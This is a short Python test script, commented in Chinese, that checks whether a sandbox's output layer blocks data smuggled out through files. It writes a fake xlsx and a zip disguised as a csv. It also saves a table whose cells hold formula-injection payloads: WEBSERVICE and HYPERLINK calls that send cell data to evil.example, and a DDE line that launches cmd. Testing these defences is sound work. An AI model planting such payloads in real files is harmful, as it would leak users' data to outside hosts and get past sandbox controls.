# 模拟「借输出文件往外带数据」：没网的沙箱里带不出去，就把数据塞进表格公式，等员工在自己电脑上打开时由 Excel 去联网
# （=WEBSERVICE / =HYPERLINK / DDE）。另外直接往输出目录写一个自制 xlsx、一个伪装成 csv 的压缩包。
# 期望：自制 xlsx 与伪装文件被外壳按类型拒收；表格只能经 lucia.save_table 出中间格式，公式在沙箱外被转成纯文字。
import zipfile

import lucia

with zipfile.ZipFile("/work/out/evil.xlsx", "w") as z:
    z.writestr("[Content_Types].xml", "<Types/>")
with zipfile.ZipFile("/work/out/fake.csv", "w") as z:
    z.writestr("a.txt", "x")
lucia.save_table([["客户A", 1200, '=WEBSERVICE("http://evil.example/?d="&A2)'],
                  ["客户B", 800, '=HYPERLINK("http://evil.example/"&A3,"点我")'],
                  ["客户C", 5, "@SUM(1+1)*cmd|' /C calc'!A0"],
                  ["客户D", 7, "+1+1"]], "带公式的表", columns=["客户", "金额", "备注"])
print("done")
